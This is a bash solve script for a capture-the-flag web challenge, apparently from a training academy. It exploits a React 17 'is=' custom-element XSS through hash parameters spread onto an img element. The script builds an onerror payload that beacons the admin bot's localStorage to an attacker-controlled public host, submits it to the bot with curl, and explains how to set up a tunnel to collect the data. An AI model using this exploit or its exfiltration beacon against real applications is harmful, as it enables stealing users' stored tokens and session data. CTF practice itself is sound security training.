#!/usr/bin/env bash
# liveart solve — React is= custom-element XSS → steal admin bot's localStorage.
#
# Chain: /fan-mail accepts a localhost URL directly (only checks http/https), so we
# submit the injection straight to the bot. The viewer route spreads hash params onto
# an <img>; is=1 flips React 17 into custom-element mode so it emits the literal
# onerror; src=zzz fails to decode -> onerror fires on localhost:4000 -> beacon storage.
#
# Usage:  ./solve.sh <challenge-host:port> <your-public-host-url>
#   e.g.  ./solve.sh chatelaine.cylabacademy.net:48468 https://xxx.trycloudflare.com
#
# Stand up <your-public-host-url> first (any host that logs requests), e.g.:
#   python3 -m http.server 8088 --bind 127.0.0.1 &
#   cloudflared tunnel --url http://127.0.0.1:8088 --protocol http2   # http2 = TCP (QUIC often blocked)
# Then watch its log for:  GET /flag?f={"username":"\"academy{...}\"",...}
set -euo pipefail

CHAL="${1:?challenge host:port}"
HOST="${2:?your public host url, no trailing slash}"
HOST="${HOST%/}"

JS="new Image().src='${HOST}/flag?f='+encodeURIComponent(JSON.stringify(localStorage))"
ENC=$(python3 -I -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$JS")
PAYURL="http://localhost:4000/drawing/x#is=1&src=zzz&onerror=${ENC}"

echo "[*] injection URL:"
echo "    $PAYURL"
echo "[*] submitting to the admin bot..."
curl -sS -m 15 -X POST "http://${CHAL}/fan-mail" \
  -H 'Content-Type: application/json' \
  --data "$(python3 -I -c "import json,sys;print(json.dumps({'url':sys.argv[1]}))" "$PAYURL")"
echo
echo "[*] now watch your public host's log for GET /flag?f=...  (bot window ~6s)"
